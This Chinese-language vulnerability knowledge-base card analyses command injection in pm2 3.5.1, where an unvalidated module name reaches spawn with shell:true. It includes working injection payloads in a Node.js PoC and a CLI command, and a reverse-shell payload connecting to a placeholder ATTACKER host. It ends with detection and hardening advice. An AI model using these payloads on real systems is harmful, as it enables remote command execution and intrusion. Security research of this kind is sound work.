---
id: web-nodejs-pm2-module-name-install-command-injection
title: pm2 3.5.1 模块名命令注入：module_name 进入 spawn(npm install, {shell:true}) 被 `;` 拼接执行任意命令
type: scenario
domain: web
path: web/nodejs
technique: pm2-module-name-spawn-shell-true-command-injection
tags:
- nodejs
- pm2
- command-injection
- rce
- child-process
- spawn
- shell-true
- npm
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: pm2 3.5.1（原文分析版本；未给出修复版本与影响区间）
verification:
  verified_by: V1246
  verified_at: '2026-12-14T11:55:50+08:00'
  notes: '已对照原文全文核对（文章无图片，正文图片占位符 src 为空，与 tmp/img 空目录一致）：Modularizer.install→NPM.install→continueInstall 链、spawn(''npm'', [''install'', module_name, ''--loglevel=error'', ''--prefix'', ...], {stdio:''inherit'', env:process.env, shell:true}) sink、Utility.getCanonicModuleName 仅用于 install_path 不改变原始 module_name、CLI 与 API 两种 PoC 及实测回显（/bin/sh: --loglevel=error: command not found）均与原文一致。affected_versions 为原文模块分析版本 3.5.1，原文未给修复版本/影响区间，按库内惯例保留并注明。无 CVE，测试环境未写入。未复现。'
url: /docs/web/nodejs/web-nodejs-pm2-module-name-install-command-injection/
draft: false
kb_aliases:
- pm2 命令注入
- pm2 install 模块名注入
- pm2.install RCE
- spawn shell true 命令注入
- npm 模块名命令注入
- continueInstall 注入
---

## 一句话结论

pm2 3.5.1 的 `Modularizer.install()` 把未经校验的 `module_name` 一路传到 `NPM.continueInstall()`，后者用 `spawn('npm', ['install', module_name, '--loglevel=error', '--prefix', ...], { shell: true })` 执行安装；`shell: true` 让 Node 把整条命令交给 `/bin/sh -c` 解释，`module_name` 中的 `;`、`$()`、`&&` 等元字符即被当作命令分隔符执行——能控制 `pm2 install` 参数或 `pm2.install()` 入参的攻击者可获得 pm2 进程权限的任意命令执行。

## 原理

- **入口链**：CLI `pm2 install <name>` 或 API `pm2.install(name)` → `lib/api/Modules/Modularizer.js` 的 `Modularizer.install(CLI, module_name, opts, cb)`，其中 `module_name` 原样传给 `NPM.install()`；`NPM.install()` 判断本地是否已安装后进入 `continueInstall(CLI, module_name, opts, cb)`。
- **sink**：`continueInstall()` 中执行
  `spawn('npm', ['install', module_name, '--loglevel=error', '--prefix', '"'+install_path+'"'], { stdio: 'inherit', env: process.env, shell: true })`。
  参数数组里 `module_name` 未做任何过滤（`Utility.getCanonicModuleName()` 只用于计算安装路径，不改变传给 npm 的原始值）。
- **为什么成立**：`child_process.spawn` 在默认（`shell: false`）时把可执行文件与参数数组直接交给 `execvp`，参数不会被 shell 解释；但一旦 `shell: true`，Node 会把 `file + args` 拼成一条命令字符串交给 `/bin/sh -c`（Windows 为 `cmd.exe /d /s /c`）执行，参数中的 `;`、`&&`、`|`、`$()`、反引号全部生效。这里是"参数数组看似安全、却被 `shell: true` 重新引入 shell 解析"的典型形态。
- **回显**：`stdio: 'inherit'` 让注入命令的输出直接进入 pm2 的终端输出，npm 的警告之后即可看到 `pwd`、`whoami` 等结果。
- **修复方向**：对 `module_name` 做 npm 包名字符白名单校验（原文只说"应该对 module_name 进行过滤"，未给出修复版本）。

## 触发条件

- 目标使用 pm2 3.5.1（或包含相同 `spawn(npm install, {shell:true})` 代码形态的版本）。
- 攻击者能控制传入 `pm2 install` 的模块名或应用调用 `pm2.install()` 的参数（如管理面板/插件市场提供"安装模块"功能、CI/运维脚本拼接外部输入）。
- 目标环境可执行 `npm` 与 `/bin/sh`（或 Windows `cmd.exe`）；无需 pm2 以外的额外权限，命令以运行 pm2 的用户身份执行。

## 利用步骤

1. CLI 直测：执行 `./pm2 install "test;pwd;whoami;uname;"`，观察 npm 输出后出现 `pwd`/`whoami`/`uname` 结果。
2. API 场景：应用内 `pm2.install(payload)` 传入 `"test;pwd;whoami;uname -a;"`，注入命令随安装流程执行。
3. 反弹 shell：`"test;bash -c 'bash -i >& /dev/tcp/ATTACKER/PORT 0>&1';"`。
4. 通过输出回显或回连确认执行身份。

## PoC

```javascript
// pm2_exploit.js
'use strict'
const pm2 = require('pm2')

const payload = "test;pwd;whoami;uname -a;"

pm2.connect(function (err) {
  if (err) { console.error(err); process.exit(2) }
  pm2.start({ script: 'app.js' }, () => {
    pm2.install(payload, {})   // 注入点：module_name 进入 spawn(..., {shell:true})
    pm2.disconnect()
  })
})
```

```bash
# CLI 等价验证
./pm2 install "test;pwd;whoami;uname;"
```

输出示例：npm 警告之后依次打印 `pwd`、`whoami`、`uname` 的结果，最后出现 `/bin/sh: --loglevel=error: command not found`（注入的 `;` 把后续参数切成了新命令）。

## 变体与关联

- 变体：分隔符可用 `;`、`&&`、`|`、`$()`、反引号；Windows 目标用 `&`/`&&`（`shell: true` 走 `cmd.exe`）。
- 关联：[[web-nodejs-strapi-plugin-install-command-injection]]（同类"包/插件名进入包管理器安装命令"，Strapi 是 `execa('npm', ['run', ...])` 由 `npm run` 内部 `sh -c` 解释，本卡是 `spawn` 显式 `shell: true` 直接拼接）；[[web-nodejs-dokploy-compose-appname-stored-command-injection]]（Node.js 服务把用户字段拼进 shell 命令的同类形态）。
- 边界：模块名白名单/转义、`shell: false`、pm2 后续版本修复时链不成立。

## 检测与防御

- 检测：pm2 进程派生的 `npm`/`sh` 命令行中出现 `;`、`$(`、反引号等元字符；pm2 日志 `[PM2][Module] Installing NPM ... module` 中模块名含非包名字符；安装流程后出现异常网络回连。
- 防御：对 `module_name` 使用 npm 包名白名单正则（如 `^(@[a-z0-9-~][a-z0-9-._~]*/)?[a-z0-9-~][a-z0-9-._~]*$`）；去掉 `shell: true`，改为直接传参数数组；不要将用户输入接入 `pm2.install()`；pm2 以低权限用户运行并限制出网。
